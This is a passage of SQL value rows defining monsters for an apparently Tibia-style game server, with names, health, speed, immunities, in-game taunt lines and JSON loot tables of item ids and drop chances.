(12857, 0, 'Feversleep', 0, 800000, 780000, 190, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"43750\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43750\"},{\"id\":\"2152\",\"count\":\"50\",\"chance\":\"65000\"},{\"id\":\"25380\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"3983;2495;2469;7894;8888;2500;2472;8885;8884\",\"count\":\"1\",\"chance\":\"3000\"},{\"id\":\"5462;2644;11118;11240;2537;2514;2499\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":1,\"chance\":\"300\"}]', NULL),
(12858, 0, 'Omrafir', 0, 100000000, 99000000, 190, 0, '[\"FIRST I\'LL OBLITERATE YOU THEN I BURN THIS PRISON DOWN!!\",\"I\'M TOO HOT FOR YOU TO HANDLE!\",\"FREEDOM FOR PRINCESS\",\"THE POWER OF HIS INTERNAL FIRE RENEWS OMRAFIR!\",\"I WILL RULE WHEN THE NEW ORDER IS ESTABLISHED!\"]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[{\"id\":\"37434\",\"count\":\"1\",\"chance\":\"25000\"}]', NULL),
(12859, 0, 'Gaz\'Haragoth', 0, 100000000, 130000000, 290, 1, '[\"NO ONE WILL ESCAPE ME!\",\"I\'LL KEEP THE ORDER UP!\",\"Minions! Follow my call!\",\"I\'ve beaten tougher demons then you even know\",\"You puny humans will be my snacks!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"11260\",\"count\":\"1\",\"chance\":\"20000\"}]', NULL),
(12860, 0, 'Golden Champion', 0, 100000000, 99000000, 290, 1, '[\"BOW TO THE POWER OF THE RUTHLESS SEVEN!\",\"DESTRUCTION!\",\"CHAOS!\",\"DEATH TO ALL!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(12861, 0, 'Arachnid Queen', 0, 100000000, 99000000, 290, 0, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[]', NULL),
(12862, 0, 'Ashee', 0, 100000000, 100000000, 290, 0, '[\"So you think you are cool?\",\"I hope it is not too cold for you! HeHeHe.\",\"Freeze!\"]', '[\"poison\",\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"40904\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"41060;36510;41298;41294;41273;28308\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(12863, 0, 'Cinnamon Ibex', 0, 100000000, 15000000, 290, 0, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'fire', '[]', NULL),
(12864, 0, 'Senkken', 0, 80000000, 35000000, 290, 0, '[]', '[\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"40993\",\"count\":\"1\",\"chance\":\"4000\"}]', NULL),
(12865, 0, 'Tyrn', 0, 80000000, 40000000, 290, 0, '[\"GRRR\",\"GRROARR\"]', '[\"paralyze\",\"invisible\",\"lifedrain\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"5924\",\"count\":\"1\",\"chance\":\"100000\"}]', NULL),
(12866, 0, 'Dromedary', 0, 0, 45, 215, 0, '[\"Snort\",\"Grunt!\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"13535\",\"count\":\"1\",\"chance\":\"800\"}]', NULL),
(12867, 0, 'Bog Raider', 0, 10000, 10000, 30, 1, '[\"Tchhh!\",\"Slurp!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"37500\"},{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"37500\"},{\"id\":\"2497;7895;2529;2656;2534\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"2477\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"5910\",\"count\":\"1\",\"chance\":\"1200\"}]', NULL),
(12868, 0, 'Tortoise', 0, 11000, 11000, 50, 1, '[]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"37500\"},{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"37500\"},{\"id\":\"2497;7895;2529;2656;2534\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"2477\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"5899\",\"count\":\"1\",\"chance\":\"800\"},{\"id\":\"5907\",\"count\":\"1\",\"chance\":\"1\"}]', NULL),
(12869, 0, 'Carrion Worm', 380, 110, 145, 1, 0, '[]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"45\",\"chance\":\"50000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"3976\",\"count\":\"5\",\"chance\":\"1754\"},{\"id\":\"11192\",\"count\":1,\"chance\":\"10000\"}]', NULL),
(12870, 0, 'Cyclops Drone', 695, 2500, 4000, 40, 0, '[\"Fee! Fie! Foe! Fum!\",\"Luttl pest!\",\"Me makking you pulp!\",\"Humy tasy! Hum hum!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"31000\"},{\"id\":\"2666\",\"count\":\"3\",\"chance\":\"12500\"},{\"id\":\"2671\",\"count\":\"1\",\"chance\":\"20000\"},{\"id\":\"2497;7895;2529;2656;2534\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"2477\",\"count\":\"1\",\"chance\":\"500\"}]', NULL),
(12871, 0, 'Cyclops', 490, 1800, 2000, 1, 0, '[\"Il lorstok human!\",\"Toks utat.\",\"Human, uh whil dyh!\",\"Youh ah trak!\",\"Let da mashing begin!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"33\",\"chance\":\"22500\"},{\"id\":\"2148\",\"count\":\"22\",\"chance\":\"22500\"},{\"id\":\"2671\",\"count\":\"1\",\"chance\":\"4500\"},{\"id\":\"2497\",\"count\":\"1\",\"chance\":\"1300\"},{\"id\":\"2529\",\"count\":\"1\",\"chance\":\"1100\"}]', NULL),
(12872, 0, 'Demon Skeleton', 620, 4000, 3500, 30, 0, '[]', '[\"paralyze\"]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"37500\"},{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"37500\"},{\"id\":\"2497;7895;2529;2656;2534\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"2477\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"2346\",\"count\":\"1\",\"chance\":\"50\"},{\"id\":\"13295\",\"count\":\"1\",\"chance\":\"2\"}]', NULL),
(12873, 0, 'Dragon', 0, 6000, 8200, 15, 0, '[\"GROOAAARRR\",\"FCHHHHH\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"37500\"},{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"37500\"},{\"id\":\"2672\",\"count\":\"3\",\"chance\":\"15500\"},{\"id\":\"2497;7895;2529;2656;2534\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"2477\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"5920\",\"count\":\"1\",\"chance\":\"2030\"}]', NULL),
(12874, 0, 'Demodras', 0, 45000, 80000, 65, 0, '[\"ZCHHHHH\",\"I WILL SET THE WORLD IN FIRE!\",\"I WILL PROTECT MY BROOD!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"20\",\"chance\":\"85000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"2\",\"chance\":\"5000\"},{\"id\":\"5919;10020\",\"count\":\"1\",\"chance\":\"15000\"}]', NULL),
(12875, 0, 'Minotaur Archer', 390, 1100, 1000, 1, 0, '[\"Ruan Wihmpy!\",\"Kaplar!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"28\",\"chance\":\"18000\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"1300\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"1100\"}]', NULL),
(12876, 0, 'Minotaur Guard', 550, 900, 1000, 15, 0, '[\"Kirll Karrrl!\",\"Kaplar!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"20\",\"chance\":\"32500\"},{\"id\":\"2666\",\"count\":1,\"chance\":\"11500\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"1300\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"1100\"}]', NULL),
(12877, 0, 'Minotaur Mage', 0, 2800, 2500, 30, 0, '[\"Learrn tha secrret uf deathhh!\",\"Kaplar!\"]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"40\",\"chance\":\"37000\"},{\"id\":\"2684\",\"count\":\"8\",\"chance\":\"7150\"},{\"id\":\"7895;2497;2529\",\"count\":1,\"chance\":\"800\"}]', NULL),
(12878, 0, 'Minotaur', 330, 150, 100, 1, 0, '[\"Kaplar!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"28\",\"chance\":\"17500\"}]', NULL),
(12879, 0, 'Orc Berserker', 590, 195, 210, 15, 1, '[\"KRAK ORRRRRRK!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"15\",\"chance\":\"26000\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"1300\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"1100\"}]', NULL),
(12880, 0, 'Orc Shaman', 0, 3000, 1800, 1, 0, '[\"Huumans stinkk!\"]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"5\",\"chance\":\"61000\"},{\"id\":\"2656\",\"count\":1,\"chance\":\"1200\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"500\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"550\"}]', NULL),
(12881, 0, 'Orc Spearman', 310, 2800, 2200, 1, 0, '[\"Ugaar!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"11\",\"chance\":\"22500\"},{\"id\":\"2666\",\"count\":1,\"chance\":\"30000\"},{\"id\":\"2497\",\"count\":1,\"chance\":\"500\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"550\"}]', NULL),
(12882, 0, 'Orc Warrior', 360, 800, 1000, 1, 0, '[\"Grow truk grrrr.\",\"Trak grrrr brik.\",\"Alk!\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"15\",\"chance\":\"30000\"},{\"id\":\"2529\",\"count\":1,\"chance\":\"1100\"}]', NULL),
(12883, 0, 'Orc', 300, 100, 110, 1, 0, '[\"Grak brrretz!\",\"Grow truk grrrrr.\",\"Prek tars, dekklep zurk.\"]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"15\",\"chance\":\"17500\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"22500\"}]', NULL),
(12884, 0, 'Rift Worm', 0, 1195, 2800, 1, 0, '[]', '[\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12885, 0, 'Rotworm', 305, 40, 65, 1, 0, '[]', '[]', NULL, 0, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"18\",\"chance\":\"26750\"},{\"id\":\"3976\",\"count\":\"5\",\"chance\":\"50000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"20000\"},{\"id\":\"2671\",\"count\":\"2\",\"chance\":\"18000\"},{\"id\":\"2530\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"2412\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"40904\",\"count\":\"1\",\"chance\":\"10\"}]', NULL),
(12886, 0, 'Skeleton Warrior', 350, 2100, 2000, 15, 0, '[]', '[\"paralyze\",\"invisible\"]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"15\",\"chance\":\"24500\"},{\"id\":\"2497\",\"count\":\"1\",\"chance\":\"1300\"},{\"id\":\"2529;2477\",\"count\":\"1\",\"chance\":\"1100\"}]', NULL),
(12887, 0, 'Skeleton', 300, 200, 200, 1, 0, '[]', '[]', NULL, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"10\",\"chance\":\"24500\"},{\"id\":\"2050\",\"count\":\"1\",\"chance\":\"25000\"},{\"id\":\"2230\",\"count\":\"1\",\"chance\":\"49750\"}]', NULL),
(12888, 0, 'Wailing Widow', 0, 12000, 12000, 50, 1, '[]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"37500\"},{\"id\":\"2148\",\"count\":\"50\",\"chance\":\"37500\"},{\"id\":\"2672\",\"count\":\"3\",\"chance\":\"15500\"},{\"id\":\"2497;7895;2529;2656;2534\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"2477\",\"count\":\"1\",\"chance\":\"500\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12889, 0, 'The Old Widow', 0, 60000, 100000, 90, 1, '[]', '[\"lifedrain\",\"paralyze\",\"poison\",\"outfit\",\"drunk\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"30\",\"chance\":\"66000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"2\",\"chance\":\"5000\"},{\"id\":\"13307;6553;5875\",\"count\":\"1\",\"chance\":\"15000\"}]', NULL),
(12890, 0, 'Dragon Lord', 0, 20250, 16500, 110, 0, '[\"ZCHHHHH\",\"YOU WILL BURN!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"33750\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"33750\"},{\"id\":\"2148\",\"count\":\"60\",\"chance\":\"33750\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"5882\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"5948\",\"count\":\"1\",\"chance\":\"1000\"}]', NULL),
(12891, 0, 'Frost Dragon', 0, 33000, 30000, 190, 0, '[\"YOU WILL FREEZE!\",\"ZCHHHHH!\",\"I am so cool\",\"Chill out!.\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'undead', '[{\"id\":\"2148\",\"count\":\"95\",\"chance\":\"23000\"},{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"23000\"},{\"id\":\"2148\",\"count\":\"85\",\"chance\":\"23000\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"23000\"},{\"id\":\"2672\",\"count\":\"1\",\"chance\":\"4000\"},{\"id\":\"2796\",\"count\":1,\"chance\":\"11000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"7290\",\"count\":\"1\",\"chance\":\"2000\"}]', NULL),
(12892, 0, 'Fury', 0, 36000, 34000, 140, 0, '[\"Ahhhhrrrr!\",\"Waaaaah!\",\"Carnage!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43000\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43000\"},{\"id\":\"2148\",\"count\":\"65\",\"chance\":\"43000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12893, 0, 'Stampor', 0, 38000, 34000, 85, 0, '[\"KRRRRRNG\"]', '[]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"43000\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"43000\"},{\"id\":\"2148\",\"count\":\"65\",\"chance\":\"43000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"13301;13300;13299\",\"count\":\"1\",\"chance\":\"900\"}]', NULL),
(12894, 0, 'Furyosa', 0, 95000, 170000, 170, 0, '[\"MUHAHA!\",\"Back in black!\",\"Die!\",\"Dieeee!\",\"Caaarnaaage!\",\"Ahhhhrrrr!\"]', '[\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"100\",\"chance\":\"75000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"25380\",\"count\":1,\"chance\":\"4500\"},{\"id\":\"5944\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"36455;11423\",\"count\":\"1\",\"chance\":\"10000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"8000\"}]', NULL),
(12895, 0, 'Hero', 0, 18750, 14000, 24, 0, '[\"Let\'s have a fight!\",\"Welcome to my battleground.\",\"Have you seen princess Lumelia?\",\"I will sing a tune at your grave.\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"55\",\"chance\":\"42500\"},{\"id\":\"2148\",\"count\":\"45\",\"chance\":\"42500\"},{\"id\":\"2666\",\"count\":\"1\",\"chance\":\"2500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12896, 0, 'Elite Akrabuut', 0, 75000, 100000, 165, 0, '[\"BOW TO THE POWER OF THE RUTHLESS SEVEN!\"]', '[\"lifedrain\",\"paralyze\",\"outfit\",\"drunk\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"50\",\"chance\":\"75000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"25380\",\"count\":1,\"chance\":\"1000\"},{\"id\":\"5911\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"5000\"}]', NULL),
(12897, 0, 'Hydra', 0, 28000, 25000, 20, 0, '[\"FCHHHHH\",\"HISSSS\"]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"24000\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"24000\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"24000\"},{\"id\":\"2666\",\"count\":\"1\",\"chance\":\"2500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12898, 0, 'Undead Cavebear', 0, 28500, 27000, 20, 0, '[]', '[\"lifedrain\",\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"24000\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"24000\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"24000\"},{\"id\":\"13291\",\"count\":\"1\",\"chance\":\"800\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12899, 0, 'The Many', 0, 85000, 130000, 50, 0, '[]', '[\"lifedrain\",\"paralyze\",\"earth\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2160\",\"count\":\"50\",\"chance\":\"75000\"},{\"id\":\"2666\",\"count\":\"2\",\"chance\":\"11111\"},{\"id\":\"40407\",\"count\":\"3\",\"chance\":\"8000\"},{\"id\":\"25380\",\"count\":1,\"chance\":\"2500\"},{\"id\":\"4850\",\"count\":\"1\",\"chance\":\"100000\"},{\"id\":\"11241\",\"count\":\"1\",\"chance\":\"5000\"}]', NULL),
(12900, 0, 'Medusa', 0, 30000, 27000, 110, 0, '[\"You will ssuch a fine ssstatue!\",\"There isss no chhhanccce of esscape\",\"Are you tired or why are you moving thhat sslow\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"46000\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"46000\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12901, 0, 'Infectanus', 0, 85000, 150000, 140, 0, '[\"You will ssuch a fine ssstatue!\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[]', NULL),
(12902, 0, 'Necromancer', 0, 32000, 29000, 115, 0, '[\"Your corpse will be mine!\",\"Taste the sweetness of death!\"]', '[\"invisible\",\"paralyze\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"60\",\"chance\":\"8250\"},{\"id\":\"2148\",\"count\":\"30\",\"chance\":\"8250\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"12431\",\"count\":\"1\",\"chance\":\"3000\"}]', NULL),
(12903, 0, 'Sea Serpent', 390, 14250, 12000, 219, 0, '[\"CHHHRRRR\",\"HISSSS\"]', '[\"paralyze\",\"invisible\",\"drown\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'blood', '[{\"id\":\"2148\",\"count\":\"90\",\"chance\":\"31000\"},{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"31000\"},{\"id\":\"2148\",\"count\":\"75\",\"chance\":\"31000\"},{\"id\":\"2195;7903;7886\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"2536;7885;7884\",\"count\":\"1\",\"chance\":\"1000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"}]', NULL),
(12904, 0, 'Serpent Spawn', 0, 24750, 22000, 160, 1, '[\"Sssssouls for the one\",\"HISSSS\",\"Tsssse one will risssse again\",\"I bring your deathhh, mortalssss\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"24169\",\"count\":\"1\",\"chance\":\"3000\"}]', NULL),
(12905, 0, 'Andras', 0, 24750, 50000, 240, 1, '[\"Sssssouls for the one\",\"HISSSS\",\"Tsssse one will risssse again\",\"I bring your deathhh, mortalssss\"]', '[\"paralyze\",\"invisible\"]', NULL, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 'venom', '[{\"id\":\"2148\",\"count\":\"80\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"70\",\"chance\":\"40500\"},{\"id\":\"2148\",\"count\":\"69\",\"chance\":\"40500\"},{\"id\":\"2498;2516;2466;2470\",\"count\":\"1\",\"chance\":\"1500\"},{\"id\":\"7884;2536;2195;2487;2519;2491;2488;2492\",\"count\":\"1\",\"chance\":\"2000\"},{\"id\":\"40407\",\"count\":\"1\",\"chance\":\"25\"},{\"id\":\"24169\",\"count\":\"1\",\"chance\":\"3000\"}]', NULL),
